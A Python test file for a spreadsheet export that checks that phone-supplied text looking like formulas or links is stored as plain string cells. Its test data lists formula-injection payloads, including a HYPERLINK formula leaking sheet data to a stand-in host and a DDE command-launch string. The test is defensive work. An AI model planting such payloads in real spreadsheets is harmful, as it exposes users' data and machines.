import io

import xlsxwriter
from openpyxl import load_workbook

from cellscribe.modules.field.web.session_cells import BOOK_OPTIONS, write_cells

HOSTILE = [
    '=HYPERLINK("https://evil.example/?"&Samples!B2,"Open")',
    "https://evil.example/leak",
    "+cmd|' /C calc'!A0",
    "@SUM(1,1)",
]


def test_formula_and_link_looking_text_stays_text() -> None:
    buffer = io.BytesIO()
    book = xlsxwriter.Workbook(buffer, BOOK_OPTIONS)
    sheet = book.add_worksheet("About")
    write_cells(sheet, 0, [*HOSTILE, 7, 2.5, None, True])
    book.close()
    cells = load_workbook(io.BytesIO(buffer.getvalue()))["About"][1]
    assert [cell.data_type for cell in cells[:4]] == ["s"] * 4
    assert [cell.value for cell in cells[:4]] == HOSTILE
    assert [cell.data_type for cell in cells[4:6]] == ["n", "n"]
    assert [cell.hyperlink for cell in cells] == [None] * len(cells)


# Phone-supplied text written by the export stays a string cell: no formula, no link.
